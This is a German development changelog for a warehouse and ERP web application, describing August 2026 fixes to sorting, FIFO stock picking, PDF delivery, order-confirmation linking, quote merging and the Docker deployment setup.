feste Reihenfolgen. Neu ist `shared/useTableSort.js` mit `useTableSort()` und
`<SortableTh>`; jede Übersicht meldet je Spalte nur, **welchen Wert** sie
sortiert, die Darstellung bleibt beim Aufrufer (die Spalte „Ordner" zeigt ein
Auswahlfeld, „Vertreter" ein Kürzel).

- Sortiert wird der **angezeigte** Wert — beim Ordner sein Name, nicht die ID.
  Ausnahme ist der Vertreter: dort sortiert `creatorSortName` nach dem Namen,
  nicht nach dem Kürzel („ABC" sucht niemand, und zwei Kollegen können dasselbe
  Kürzel tragen).
- **Leere Werte stehen immer unten**, in beide Richtungen. Ein Beleg ohne Ordner
  ist keine „kleinste" Sortierung, sondern eine fehlende Angabe.
- Zahlen numerisch, alles andere über `localeCompare(…, { numeric: true })` —
  damit bleibt `ANG-2026-00009` vor `ANG-2026-00010`, auch fünfstellig.
- Vorbelegung überall „Erstellt, neueste zuerst" — das war bisher die faktische
  Reihenfolge.
- In `PurchaseOrdersPage` bleibt die Gruppierung nach Teilbestellungen erhalten:
  eine Gruppe steht dort, wo ihre erste Bestellung in der Sortierung landet.

**2) Bestellung: „Bestellt" statt sofort „Bestellung PDF".** Das PDF ist der
Beleg der *abgeschickten* Bestellung; solange sie Entwurf war, ließ sich trotzdem
eines ziehen. Der Knopf heißt jetzt „Bestellt" (`PUT /purchase-orders/{id}` mit
`status: "ordered"`), und **erst danach** erscheint „Bestellung PDF".

- Bei `merged` (in einer Sammelbestellung aufgegangen) und `cancelled` gibt es
  keinen der beiden Knöpfe — beides lässt sich nicht mehr bestellen.
- Die Rückfrage nennt die Folge: der Statuswechsel legt zusätzlich die
  **Auftragsbestätigung** an. Die gab es an dieser Stelle schon immer, sie kam
  nur unangekündigt.
- **Fix nebenbei:** Der Server prüft „Angebot muss freigegeben sein" jetzt
  **vor** dem Schreiben. Vorher lief `update_one` zuerst und der `raise` danach —
  die Bestellung stand nach dem 400 auf „bestellt", ohne dass es eine AB gab, und
  ein zweiter Versuch nach der Freigabe tat gar nichts mehr, weil der Status
  schon passte.

**3) BEST-2026-00106: Entnahme in falscher FIFO-Reihenfolge.** Gemeldet als
„erst 10.000, dann 20.000 statt direkt 30.000". Zwei Befunde:

- Dass **zwei** Lose angefasst wurden, ist richtig — kein einzelnes Los hatte
  30.000 Stück. Auf der Kundenseite entstand trotzdem *eine* Position über
  30.000; die zwei Zeilen stehen nur im Lagerbestand, als Abgang je Quell-Los.
- Die **Reihenfolge** war falsch. `perform_lager_pick` sortierte über
  `.sort("created_at", 1)`, und `created_at` wurde uneinheitlich geschrieben:
  der Wareneingang legte es als ISO-**String** an, Restposten-Split und
  Zugangsbuchung als **datetime**. MongoDB sortiert erst nach BSON-Typ und dann
  nach Wert — String steht vor Date. Damit lief jedes vom Wareneingang erzeugte
  Los grundsätzlich vor jedem anderen, unabhängig vom Alter. Konkret: 20.000 aus
  dem jüngeren Los (17.08. 18:46), danach 10.000 aus dem älteren (17.08. 17:07),
  statt 18.000 + 12.000.
- Fix dreifach: `logistics_service.fifo_order()` sortiert **in Python** über
  `_iso_timestamp` (kommt mit beiden Typen klar), `routes/warehouse.py` schreibt
  `created_at` künftig als datetime, und
  `scripts/migrate_packing_item_dates.py` (idempotent) stellt den Altbestand um.
  Die Python-Sortierung bleibt trotzdem: ein einziger String-Schreiber genügt,
  um die Reihenfolge wieder zu kippen.

**4) „Vorab-Lieferung" erklärt** — keine Codeänderung, siehe CLAUDE.md §5.5c.
Der Haken ist eine *Erlaubnis*, keine Automatik: gesetzt darf `pick-stock` eine
Teilmenge entnehmen, ohne ihn wartet die Position, bis die ganze offene Menge im
Lager liegt. Auf die Bestellung wirkt er nicht — die Fehlmenge geht so oder so
mit.

**5) Freigegebene Menge ist am Beleg sichtbar.** Die Freigabe legt die gewählte
Staffelmenge in `selected_quantity`; `quantity` bleibt die angebotene
Basismenge. Am Angebot stand die Auswahl nirgends — sie war nur im
Freigabe-Dialog zu sehen, während Bestellung und AB längst mit der anderen Zahl
rechneten (`utils/pricing.effective_quantity`).

- Feld „Menge" zeigt jetzt die **wirksame** Menge mit grünem Badge
  „freigegeben"; weicht sie ab, steht die angebotene klein darunter.
- Die Staffelmengen-Chips markieren die freigegebene Menge grün. Steht sie in
  keiner Staffel (Staffeln nach der Freigabe geändert), erscheint ein
  Hinweis statt gar nichts.
- Existieren Artikel-Varianten, markiert `QuoteVariantsSection` dieselbe Menge in
  der Spalte „Menge" (neue Prop `selectedQuantity`).
- Der Block lag doppelt im Bearbeiten- und im Anzeigemodus und steht jetzt
  einmal als `staffedPricesBlock`. Gilt über `QuoteItemCard` zugleich für die
  **Auftragsbestätigung**.

**6) Lagerware-Spezifikationen sind nicht mehr änderbar.** Eine Lagerware liegt
fertig im Lager; eine im Angebot geänderte Materialstärke gäbe es dort nicht.
`InquiryPositionForm` kennt dafür `specsLocked`: Produkt, Artikel,
Produkteigenschaften und Template-Felder werden dann über `ProductSpecDisplay` /
`TemplateValuesDisplay` **gelesen** statt bearbeitet. Menge, Staffeln, Preis und
Anhänge bleiben bearbeitbar — die gehören zum Kundenauftrag, nicht zum Produkt.
Auf der Angebots-Detailseite gilt dasselbe: `QuoteItemCard` fällt bei
`is_stock_item` auch im Bearbeiten-Modus in die Anzeige-Darstellung.

**Betroffene Dateien:**
`frontend/src/components/shared/useTableSort.js` (neu),
`sales/SalesQuotesPage.js`, `sales/OrderConfirmationsPage.js`,
`sales/salesinquiry/InquiryListView.js`, `purchase/PurchaseOrdersPage.js`,
`purchase/purchase-inquiries/InquiriesListTable.js`,
`purchase/purchase-order-detail/PurchaseOrderHeader.js`,
`purchase/PurchaseOrderDetailPage.js`, `sales/quote/QuoteItemCard.js`,
`sales/salesinquiry/InquiryPositionForm.js`, `sales/quote/form/QuotePositionForm.js`,
`backend/routes/purchase.py`, `backend/routes/warehouse.py`,
`backend/services/logistics_service.py`,
`backend/scripts/migrate_packing_item_dates.py` (neu),
`backend/tests/test_fifo_order.py` (neu),
`backend/tests/test_purchase_order_mark_ordered.py` (neu).

**Verifikation:** 99 Tests grün (`test_lager_pick`, `test_internal_warehouse`,
`test_stock_articles`, `test_stock_quote_flow`, `test_split_off`,
`test_fifo_order`, `test_purchase_order_mark_ordered`), Frontend
„Compiled successfully", undef-Check ohne neue Befunde. Migration auf der
Entwicklungs-DB gelaufen (5 Positionen umgestellt, zweiter Lauf meldet „nichts
zu tun").

### PDFs im neuen Tab, aufklappbare Lager-Bewegungen, Feinschliff – 2026-08-19

Vier Nachbesserungen zum Tagesbetrieb.

**1) Bewegungen und Historie im Lagerbestand sind aufklappbar, zu als Vorgabe.**
Beide Blöcke wachsen mit jeder Buchung und schoben die Funktionen und
Produkt-Infos aus dem Blick. Neu ist `StockGroupDetails.CollapsibleBlock`: der
Kopf zeigt Titel und Anzahl, aufgeklappt wird per Klick. Die Zahl allein
beantwortet die häufigste Frage („gibt es überhaupt Bewegungen?") ohne dass
etwas aufgeht.

**2) Die Freigabe wird nur noch an einer Stelle markiert.** Die wirksame Menge
stand im Feld „Menge" mit Badge *und* grün bei den Staffelmengen — zweimal
dasselbe las sich wie zwei Aussagen. Das Badge im Feld „Menge" ist weg; dort
steht weiter die wirksame Menge (und, falls abweichend, klein die angebotene).
Markiert wird ausschließlich bei den Staffelmengen bzw. in der Artikeltabelle —
dort ist die Auswahl auch inhaltlich zu Hause, weil man erst dort die
Alternativen sieht.

**3) Beleg-PDFs öffnen im neuen Tab statt herunterzuladen.** Der Regelfall ist
Ansehen, nicht Ablegen; wer das PDF behalten will, lädt es aus dem PDF-Viewer.

- Frontend: neu `utils/downloadFile.openPdfInNewTab(path)` neben dem
  bestehenden `downloadViaServerUrl`. Beide bauen die URL jetzt über den
  gemeinsamen `serverUrl(path)` (Top-Level-Navigation + `?token=`) und öffnen
  über `openTab`.
- **Nachtrag (gleicher Tag):** `openTab` benutzt `window.open` **ohne**
  `noopener`. Mit dem Feature gibt der Aufruf laut Spezifikation *immer* `null`
  zurück, auch bei Erfolg — die Erkennung „Popup-Blocker" schlug deshalb bei
  jedem geöffneten PDF an und zeigte eine Fehlermeldung, obwohl der Tab offen
  war. Die Fenstertrennung passiert jetzt nachträglich über `win.opener = null`.
  Derselbe Denkfehler steckte schon in `downloadViaServerUrl`: dort lief bisher
  bei *jedem* Download zusätzlich der Hidden-Iframe-Fallback, die Datei wurde
  also doppelt angefordert.
- **Bewusst kein Blob.** Chrome blockiert `blob:`-URLs im Iframe; mehrere
  Stellen holten das PDF trotzdem per `responseType: 'blob'` und öffneten es so.
  Die sind mit umgestellt.
- Backend: `Content-Disposition` muss `inline` sein — mit `attachment` landete
  die Datei trotz neuem Tab im Download-Ordner und der Tab bliebe leer.
  `FileResponse(filename=…)` setzt immer `attachment`, deshalb neu
  `routes/helpers/responses.inline_pdf(path, filename)` (mit `filename*`
  nach RFC 5987, gleiche Konvention wie `customer_files`).
- Umgestellt: Angebot, AB, Bestellung, Laufzettel (beide Endpunkte), Rechnung,
  Gutschrift, Mahnung, Lieferschein, Pickliste.
- **Nicht umgestellt** — echte Dateidownloads bleiben `attachment`:
  DATEV-Stapel, Eingangsrechnungs-Dateien, Frachtdokumente, Kundendateien.
- Nebeneffekte: Der Ladezustand am Laufzettel-Knopf und am Bestell-PDF entfällt
  (es gibt keinen Zwischenschritt mehr), `ViewRunningSheetModal` ersetzt sein
  `alert()` durch einen Toast und braucht keinen `apiClient` mehr. Der
  Lieferschein-Endpunkt setzt den Beleg beim Abruf auf „gedruckt" — weil der
  Abruf jetzt im anderen Tab läuft, lädt `DeliveryNoteTab` die Liste kurz
  verzögert nach.

**4) „Löschen" bei einer geplanten Auslagerung entfernt.** Der Knopf saß direkt
neben „Planung aufheben" und tat etwas ganz anderes: er entfernte die
reservierte Menge ersatzlos, ohne sie ins Lager zurückzubuchen — Warenverlust
per Mausklick. Es bleibt „Planung aufheben"; danach liegt die Menge wieder frei
im Bestand und lässt sich dort ganz normal korrigieren oder löschen.
`useStockData.deletePlanned` ist entfallen.

**Betroffene Dateien:**
`frontend/src/utils/downloadFile.js`,
`frontend/src/components/logistics/stock/StockGroupDetails.jsx`,
`logistics/stock/PlannedDetails.jsx`, `logistics/stock/useStockData.js`,
`logistics/StockTab.js`, `logistics/PacklistTab.js`, `logistics/DeliveryNoteTab.js`,
`logistics/freight/useFreightData.js`, `warehouse/WarenAusgangTab.js`,
`sales/quote/QuoteItemCard.js`, `sales/quote/ViewRunningSheetModal.js`,
`sales/SalesQuoteDetailPage.js`, `sales/SalesQuotesPage.js`,
`sales/OrderConfirmationDetailPage.js`, `sales/OrderConfirmationsPage.js`,
`purchase/PurchaseOrderDetailPage.js`,
`purchase/purchase-order-detail/PurchaseOrderHeader.js`,
`accounting/OutgoingInvoicesTab.js`, `accounting/CreditNotesTab.js`,
`accounting/DunningTab.js`,
`backend/routes/helpers/responses.py` (neu), `backend/routes/helpers/__init__.py`,
`backend/routes/sales.py`, `backend/routes/purchase.py`,
`backend/routes/invoices.py`, `backend/routes/logistics.py`.

**Verifikation:** 120 Tests grün (u. a. `test_credit_notes`, `test_storno_invoice`,
`test_customer_files` — letzteres prüft, dass Kundendateien weiter `attachment`
liefern —, dazu die Lager-/Lagerware-Suiten). Per `curl` gegen die laufende API
bestätigt: Angebot, AB und Bestellung antworten jetzt mit
`Content-Disposition: inline`. Frontend „Compiled successfully", undef-Check
ohne neue Befunde.

### Auftragsbestätigung: Bindung an Bestellung *und* Angebot – 2026-08-19

**Problem.** Die AB entstand ursprünglich nur aus der Bestellung. Das Modell
`OrderConfirmation` führte `purchase_order_id` und `order_number` als
**Pflichtfelder** und kannte `sales_quote_id`/`quote_number` überhaupt nicht.
Seit es „Angebot → Auftragsbestätigung" gibt, schreibt dieser Weg `None` in
beide Pflichtfelder — was nur deshalb nie auffiel, weil `OrderConfirmation`
zwar in `routes/sales.py` importiert, aber **nirgends als `response_model`**
benutzt wird: ABs laufen als rohe Dicts durch.

Drei konkrete Folgen:

1. **Drei Stellen suchten die AB allein über `purchase_order_id`** — der
   Wareneingang (`warehouse.py`), „an die Logistik geben" (`logistics.py`) und
   der Doppel-Erzeugungsschutz (`purchase.py`). Eine direkt aus dem Angebot
   erzeugte AB war für sie unsichtbar; die Verpackungspositionen trugen dann
   weder `order_confirmation_id` noch `confirmation_number`.
2. **Zwei ABs zum selben Vorgang.** Wer erst „Angebot → AB" benutzte und danach
   die Bestellung auf „bestellt" setzte, bekam eine zweite AB mit denselben
   Positionen und eigener Nummer. Davor warnte nur ein weicher Dialog
   („Trotzdem erstellen").
3. Das Modell beschrieb die Daten falsch — in der Datenbank standen bereits ABs
   beider Sorten (8 über die Bestellung, 2 direkt aus dem Angebot).

**Der Merksatz, der jetzt gilt:** *Die Verknüpfung hängt an der Bestellung, der
Inhalt kommt aus dem Angebot.* Der zweite Teil war nie strittig —
`resolve_confirmation_items` lehnt die Bestellung als Preisquelle ausdrücklich
ab (sie führt EK-Preise) und löst jede Position über `sales_quote_id` +
`quote_position_number` zurück ins Angebot auf.

**Fix.**

- **Modell** (`models/sales.py`): `purchase_order_id`/`order_number` sind
  optional, `sales_quote_id`/`quote_number` sind neu, dazu die tatsächlich
  geschriebenen Felder `subtotal`, `tax_amount`, `internal_notes`,
  `transport_costs`, `transport_provider`, `transport_calculation_data`.
  Mindestens einer der beiden Bezüge ist gesetzt, nie zwingend beide.
- **Neu `routes/helpers/confirmations.py`** als einzige Stelle der Zuordnung:
  - `find_confirmation_for_order(db, order)` — erst über die Bestellung, dann
    über das Angebot, dort aber **nur herrenlose ABs**. Eine AB, die schon zu
    einer *anderen* Bestellung desselben Angebots gehört, ist nicht die
    gesuchte: bei mehreren Lieferanten entsteht je Bestellung eine eigene.
  - `adopt_orphan_confirmation(db, order)` — „Bestellt" trägt den Bestellbezug
    an einer aus dem Angebot erzeugten AB nach, statt eine zweite anzulegen.
    Die Positionen bleiben unberührt; die aus dem Angebot sind vollständiger
    als die der Bestellung (Lagerware steht dort gar nicht).
  - `order_positions_already_confirmed(db, order)` — schließt die Lücke bei
    **mehreren Lieferanten**: die zweite Bestellung fände keine herrenlose AB
    mehr und legte eine mit längst bestätigten Positionen an. Im Normalfall —
    je Bestellung eine eigene AB — greift das nicht, weil die ABs disjunkte
    Angebotspositionen tragen.
  - `quote_id_of` / `quote_position_numbers` als geteilte Kleinteile; letzteres
    kapselt die Regel „`quote_position_number`, sonst `position_number`".
- **Echter Doppelschutz statt Rückfrage:** `convert-to-confirmation` lehnt mit
  400 ab, wenn es zum Angebot schon eine AB gibt, und nennt deren Nummer. Das
  Frontend zeigt die Servermeldung; `checkConversionWarning` entfällt auf
  diesem Weg (für die Bestell-Umwandlung bleibt es).

**Kein Migrationsbedarf.** Die beiden vorhandenen ABs ohne Bestellbezug
(AB-2026-00023, AB-2026-00036) gehören zu Angeboten, zu denen es überhaupt
keine Bestellung gibt — es gäbe nichts zu verknüpfen. Der Fallback zur Laufzeit
deckt sie ohnehin ab.

**Nebenbei: `test_lager_pick` war nicht wiederholbar.**
`test_planned_pick_stays_in_stock_as_own_position` prüfte
`totals["geplant"] == 2000`. Das ist die Summe **aller** reservierten Positionen
des Lagers — der Test hielt nur auf einer leeren Datenbank und schlug fehl,
sobald irgendeine andere Reservierung existierte, auch eine aus einem früheren
Lauf. Geprüft wird jetzt die eigentliche Zusage: die eigene Menge steht in
`planned`, und `totals.geplant` ist die Summe der gelieferten Zeilen.

**Betroffene Dateien:** `backend/models/sales.py`,
`backend/routes/helpers/confirmations.py` (neu),
`backend/routes/helpers/__init__.py`, `backend/routes/sales.py`,
`backend/routes/purchase.py`, `backend/routes/logistics.py`,
`backend/routes/warehouse.py`,
`frontend/src/components/sales/SalesQuoteDetailPage.js`,
`backend/tests/test_confirmation_linking.py` (neu),
`backend/tests/test_lager_pick.py`.

**Verifikation:** 237 Tests grün, darunter 15 neue in
`test_confirmation_linking.py` (Fake-Motor für die Zuordnungslogik, drei
Endpunkt-Tests für Übernahme und Doppelschutz in beiden Richtungen).
`test_lager_pick` läuft jetzt zweimal hintereinander grün. Frontend
„Compiled successfully", undef-Check ohne neue Befunde.

> Die bekannten Altlasten-Suiten mit fest verdrahteten IDs
> (`test_purchase_order_edit`, `test_invoice_prefill_delivery_note`,
> `test_combine_purchase_orders`, `test_prospect_conversion_combined_order`)
> scheitern unverändert — die referenzierten Belege existieren in dieser
> Datenbank nicht und wurden auch vorher nicht gefunden.

### Sammelangebot: mehrere Angebote zusammenführen – 2026-08-19

Gewünscht als Gegenstück zur Sammelbestellung. Vier Punkte lassen sich nicht
1:1 übertragen; sie wurden vorab entschieden:

| | Sammelbestellung | Sammelangebot |
|---|---|---|
| gemeinsamer Nenner | Lieferant | **Kunde** |
| erlaubte Status | alles außer ordered/delivered/completed/merged | **nur `draft` und `sent`** |
| Projektnummer | erbt die der ersten Quelle | **eigene, neue** |
| Quellen danach | Status `merged` + `merged_into` | genauso |

**Warum der Kunde und nicht der Lieferant.** Bei der Bestellung ist das Bündeln
über mehrere Kunden gewollt — die Ware geht an einen Lieferanten. Beim Angebot
ist es umgekehrt: der Beleg geht an genau eine Adresse. Käme er von mehreren
Kunden, hingen zusätzlich die Positionsanhänge (Druckdaten, §5.9) an fremden
Kundenablagen.

**Warum nur Entwurf und Versendet.** Die Freigabe hält je Position die gewählte
Staffelmenge und Spezifikation fest (`selected_*`). Beim Kombinieren ginge sie
verloren oder wanderte ungeprüft mit, und der Sammelbeleg müsste die Freigabe
ohnehin neu durchlaufen. „Versendet" ist dagegen unkritisch: der Kunde hat das
Angebot gesehen, aber nichts zugesagt.

**Umsetzung.**

- `POST /sales-quotes/combine` (`routes/sales.py`). Prüft: mindestens zwei
  Angebote, alle gefunden, derselbe Kunde, Status in
  `COMBINABLE_QUOTE_STATUS`, keines schon zusammengeführt.
- Der Sammelbeleg bekommt **eigene Angebots- und Projektnummer**. Die Herkunft
  steht am Beleg (`merged_from`) und an **jeder Position**
  (`source_quote_id`, `source_quote_number`, `source_position_number`) — die
  Positionsnummer wird fortlaufend neu vergeben, ohne die alte fände man die
  Position im Quellangebot nicht wieder.
- **Positions- und Varianten-IDs werden neu vergeben**, anders als bei der
  Sammelbestellung. Dort bleiben sie, weil `resolve_confirmation_items` über
  die Item-ID zurückfindet; hier bleiben die Quellangebote als Dokumente
  bestehen und zwei Belege dürfen nicht dieselben IDs tragen (§5.1b). Die
  Rückverfolgung läuft über die `source_*`-Felder.
- **Nicht übernommen:** Transportkalkulation (gilt für die alte
  Zusammenstellung und wäre danach falsch), Freigabe, die Verweise auf die
  Anfragen und der Laufzettel. Die Notizen der Quellen wandern mit
  Herkunftsmarke (`[ANG-…] …`) in die Notiz des Sammelbelegs.
- **Modell:** `merged_into`/`merged_from` an `SalesQuote`, die `source_*`-Felder
  an `QuoteItem`. Ohne die Modellfelder stripte `response_model=SalesQuote` sie
  aus der Detailantwort und die Badges blieben leer.
- **Die Quellen sind danach aus dem Ablauf raus.** Neben dem Status sperren
  jetzt `approve` **und** `convert-to-confirmation` ein zusammengeführtes
  Angebot. Letzteres prüft keinen Status und wäre sonst durchgekommen —
  dieselben Positionen liefen dann zweimal in eine AB.
  `convert-to-purchase-order` fällt schon über den Status.

**Frontend.** `SalesQuotesPage` bekommt den Modus „Angebote kombinieren" mit
Auswahlspalte, Hinweisleiste und Bestätigung — gleiche Bedienung wie bei der
Bestellung. Der Kunde der ersten Auswahl sperrt alle übrigen Zeilen (dort der
Lieferant). Die Quellen erscheinen eingeklappt unter dem Sammelbeleg; ist der
gerade weggefiltert, bleiben sie als eigene Zeile stehen — die Bestellübersicht
blendet sie in dem Fall wortlos aus. Der Statusfilter kennt neu
„Zusammengeführt", die Detailseite zeigt „Sammelangebot aus …" bzw.
„Zusammengeführt in …" samt Hinweis, dass der Sammelbeleg weitergeführt wird.
Die Zeilen-Darstellung ist dabei aus dem inline-`map` in ein `renderQuoteRow`
gewandert, weil Gruppenkopf und eingerückte Quellzeile dieselbe Zeile brauchen.

**Betroffene Dateien:** `backend/routes/sales.py`, `backend/models/sales.py`,
`frontend/src/components/sales/SalesQuotesPage.js`,
`frontend/src/components/sales/SalesQuoteDetailPage.js`,
`backend/tests/test_combine_sales_quotes.py` (neu).

**Verifikation:** 264 Tests grün, darunter 12 neue in
`test_combine_sales_quotes.py` (Normalfall mit Herkunft je Position, eigene
Nummern, neue Positions-IDs, Summen, und je ein Fall für fremder Kunde,
freigegeben, versendet, bereits zusammengeführt, nur ein Angebot, unbekannte ID,
gesperrte Freigabe, gesperrte AB). Frontend „Compiled successfully", undef-Check
ohne neue Befunde.

### Herkunftskunde der Lagerware – 2026-08-19

**Problem.** „Zum Lager schicken" aus der Pickliste ersetzt `customer_*` durch
den Lager-Kunden — anders zählte die Menge nicht zum Lagerbestand (§5.5a). Damit
war der Kunde, für den die Ware produziert wurde, danach weg: er stand nur noch
indirekt in der Audit-Notiz (als Bestellnummer). Beim späteren „An Kunde
versenden" musste man ihn im kompletten Kundenstamm neu heraussuchen, obwohl die
Ware fast immer an genau diesen Kunden zurückgeht.

**Fix.** Die eingelagerte Position merkt sich den Kunden als **Herkunft**:

- `split_off(target="lager")` schreibt `origin_customer_id/_number/_name`. War
  die Quelle selbst schon ein Lagerlos, bleibt dessen Herkunft stehen — der
  Lager-Kunde ist keine. Die Audit-Notiz nennt die Herkunft mit.
- Die Felder mussten an `PackingItem`: `GET /packing-items/{id}` hängt an
  `response_model=PackingItem` und stripte sie sonst wieder weg (derselbe
  Stolperstein wie bei `merged_into` am Angebot).
- `GET /internal-warehouse-stock` liefert je Zeile `origin_customers` — je
  Herkunft eine Zeile mit Menge, `customer_id: null` für Lose ohne — und
  `origin_customer` als **eindeutigen** Vorschlag. Bezugsgröße ist `offen`: nur
  diese Menge kann `perform_lager_pick` nehmen.

**Die zentrale Entscheidung: nur bei Eindeutigkeit vorbelegen.** Eine
Bestandszeile fasst Produkt + Artikel zusammen und kann Lose verschiedener
Kunden enthalten — 2.000 Restposten von A, 3.000 von B, 10.000 aus einer
Zugangsbuchung ohne Herkunft. Die Entnahme läuft per FIFO über alle Lose. Ein
Vorschlag wäre deshalb falsch, sobald mehr als eine Herkunft im Spiel ist (auch
„eine Herkunft plus Lose ohne" zählt als gemischt). `_origin_summary` setzt
`origin_customer` nur, wenn genau eine Herkunft übrig bleibt.

**Der FIFO bleibt unverändert.** Die Herkunft ist Information und Bequemlichkeit,
kein Filter: `perform_lager_pick` greift weiter auf das älteste Los, egal woher
es kam. Bewusst so entschieden — eine herkunftsabhängige Entnahme hätte die
Reihenfolge für alle geändert.

**UI.**

- `LagerPickModal`: eindeutige Herkunft steht als Ziel sichtbar da, das
  Kunden-Dropdown erscheint erst über die Checkbox **„Kunde ändern"**. Beim
  Zurückschalten fällt die Auswahl wieder auf die Herkunft. Bei gemischtem
  Bestand kein Vorschlag, dafür eine Auflistung, welche Herkünfte mit welcher
  Menge im Lager liegen — sonst wüsste niemand, wessen Ware da eigentlich liegt.
- Bestandszeile: Badge „für &lt;Kunde&gt;" bzw. „Herkunft gemischt" (Tooltip mit
  den Mengen je Herkunft).
- Bewegungen: die Zugangszeile nennt die Herkunft im Text.
- `SplitOffModal`: sagt beim Einlagern ausdrücklich zu, dass der Kunde als
  Herkunft erhalten bleibt und später vorbelegt ist.

**Betroffene Dateien:** `backend/services/logistics_service.py`,
`backend/models/logistics.py`,
`frontend/src/components/logistics/LagerPickModal.jsx`,
`logistics/SplitOffModal.jsx`, `logistics/StockTab.js`,
`backend/tests/test_split_off.py`.

**Verifikation:** 177 Tests grün, darunter 5 neue in `test_split_off.py`
(Herkunft wird gemerkt, Teilbestellung bekommt keine, eindeutige Herkunft wird
gemeldet, gemischte belegt nicht vor, ein Los ohne Herkunft macht die Zeile
uneindeutig). Frontend „Compiled successfully", undef-Check ohne neue Befunde.

> **Altbestand hat keine Herkunft.** Das Feld entsteht erst beim Einlagern; was
> vorher im Lager lag, bleibt ohne. Eine Migration wäre Raterei — die Zuordnung
> ist aus den vorhandenen Daten nicht sicher rekonstruierbar.

### Sortierbare Tabellen in Buchhaltung und Lager – 2026-08-20

Fortsetzung der Sortierung aus den Verkaufs-/Einkaufsübersichten (2026-08-19),
mit demselben `shared/useTableSort.js`. Keine Backend-Änderung.

**Buchhaltung:**

| Tab | sortierbar nach |
|---|---|
| Ausgangsrechnungen | Rechnungsnummer, Kunde, Datum, Fälligkeit, Betrag, Status |
| Rechnungskorrekturen | Korrektur-Nr., Zu Rechnung, Kunde, Datum, Grund, Betrag, Verrechnungsart, Status |
| Mahnwesen | Rechnung, Kunde, Fällig seit, Überfällig, Offener Betrag, Letzte/Nächste Stufe |
| DATEV-Export (Buchungsvorschau) | Belegart, Beleg, Datum, Buchungstext, S/H, Konto, Gegenkonto, USt %, Betrag |

**Lager:** Wareneingang — KW, Bestellung, Kunde, Soll-Menge, Ist-Menge,
Logistik.

**Sortiert wird durchweg der angezeigte Wert**, nicht der rohe Schlüssel: beim
Kunden sein Name statt der ID, bei Grund, Status und Mahnstufe das Label. Sonst
stünde die Liste in einer Reihenfolge, die auf dem Bildschirm keinen Sinn ergibt.

**Vorbelegung je Tabelle fachlich gewählt** statt überall gleich: Rechnungen und
Korrekturen nach Datum (neueste zuerst), das Mahnwesen nach „am längsten
überfällig" — das ist die Reihenfolge, in der man die Liste abarbeitet —, die
DATEV-Vorschau nach Datum aufsteigend (so wird auch gebucht), der Wareneingang
nach KW.

**Zwei Besonderheiten:**

- **Der Wareneingang sortiert Gruppen, keine Zeilen.** Die Tabelle fasst
  Positionen je Bestellung zusammen; sortierte man die Positionen, fiele die
  Gruppierung auseinander. Klickbar sind deshalb nur Spalten mit Bedeutung auf
  Gruppenebene — KW, Bestellung und Kunde stehen einmal je Gruppe, Soll- und
  Ist-Menge werden summiert, „Logistik" gilt erst als erledigt, wenn alle
  Positionen raus sind. „Produkt / Maße", „Toleranz" und „Muster" gehören zur
  einzelnen Position und bleiben absichtlich unsortierbar.
- **Die DATEV-Vorschau setzt für fehlende Konten den Platzhalter „fehlt"** statt
  eines leeren Werts. Leere Werte stehen in `useTableSort` immer unten — genau
  die Zeilen, die man beim Sortieren nach Konto sucht, wären sonst ans Ende
  gerutscht.

**Nicht umgesetzt — kartenbasierte Listen ohne Kopfzeile:** Eingangsrechnungen
(`IncomingInvoicesTab`), Warenausgang (`WarenAusgangTab`) und Kommissionierung
(`VerpackungTab`) rendern aufklappbare Karten, keine Tabelle. Dort gibt es gar
keinen Spaltenkopf zum Anklicken; die Kommissionierung gruppiert zusätzlich nach
Kunde und Palettengruppe, eine flache Sortierung risse die Gruppen auseinander.
Eine Kopfzeile nachzurüsten wäre ein eigener UI-Umbau.

**Betroffene Dateien:** `accounting/OutgoingInvoicesTab.js`,
`accounting/CreditNotesTab.js`, `accounting/DunningTab.js`,
`accounting/DatevExportTab.js`, `warehouse/WarenEingangTab.js`.

**Verifikation:** Frontend „Compiled successfully", undef-Check ohne neue
Befunde. Rein clientseitige Darstellungsänderung — die Datenpfade sind
unberührt.

### Toter nginx-Service entfernt, Server-Anleitung um Update und Migrationen ergänzt – 2026-08-20

**Anlass.** Beim Update des Linux-Demoservers brach der Start ab:

```
error mounting "/home/aytekin/Wawi/nginx/nginx.conf" to rootfs at
"/etc/nginx/nginx.conf": not a directory
```

Ursache war ein Aufruf **ohne** `-f docker-compose.server.yml`. Compose nahm
damit `docker-compose.yml`, also den Dev-Stack. Dessen `nginx`-Service band
`./nginx/nginx.conf` ein — diese Datei hat es nie gegeben, im Ordner `nginx/`
liegt nur `nginx.conf.docker-compose-only`. Docker legt eine fehlende
Bind-Mount-Quelle als **Verzeichnis** an und scheitert dann daran, ein
Verzeichnis auf eine Datei zu mounten.

Der Service war seit jeher unbrauchbar (CLAUDE.md §8 hielt das schon fest),
richtete aber Schaden an: Auf dem Server startete er nebenbei den kompletten
Dev-Stack gegen die **Produktionsdatenbank**, weil beide Compose-Dateien auf
demselben Projektnamen `wawi` landen — der Server-Stack setzt ihn per `name:`,
der Dev-Stack erbt ihn vom Ordner — und sich damit das Volume
`wawi_mongodb_data` teilen.

**Fix.**

- **`nginx`-Service aus `docker-compose.yml` entfernt.** An seiner Stelle steht
  ein Kommentar mit der Begründung, damit ihn niemand wieder aufnimmt. HTTPS
  macht Caddy im Server-Stack. Die drei verbleibenden Dienste sind `mongodb`,
  `backend`, `frontend`; beide Compose-Dateien wurden nach der Änderung gegen
  einen YAML-Parser geprüft.
- **`docker compose down` ohne `-f` ist keine Empfehlung mehr.** Wegen des
  gemeinsamen Projektnamens kann es die Container des Server-Stacks mitreißen.
  Die Anleitung nennt jetzt an beiden Stellen (Schritt 5 und Schritt 10) den
  gezielten Weg über `docker rm -f business_central_*`.

**`deploy/README-Server.md` erweitert.** Sie beschrieb bisher nur die
Erstinstallation und den Kurz-Zyklus `git pull` + `up -d --build`. Neu:

- **8a — größeres Update mit echten Daten:** Rollback-Anker (`git rev-parse
  --short HEAD` notieren), `mongodump` vor dem Update, `git pull --ff-only`
  (bricht ab, statt still zu mergen).
- **8b — Migrationen:** Tabelle der vier relevanten Skripte mit Dringlichkeit.
  Wichtigster Hinweis: der Modulpfad im Container heißt **`scripts.…`**, nicht
  `backend.scripts.…` wie lokal — im Image *ist* `/app` der Backend-Ordner.
  `migrate_packing_item_dates` ist die dringliche: ohne sie entnimmt der
  Lager-FIFO weiter in der falschen Reihenfolge.
- **8c — Rollback:** `git reset --hard` auf den notierten Hash, optional
  `mongorestore --drop` mit der ausdrücklichen Warnung, was das löscht.
- **Troubleshooting:** neue Zeile für genau diesen Mount-Fehler.

**Betroffene Dateien:** `docker-compose.yml`, `deploy/README-Server.md`,
`CLAUDE.md` (§8).

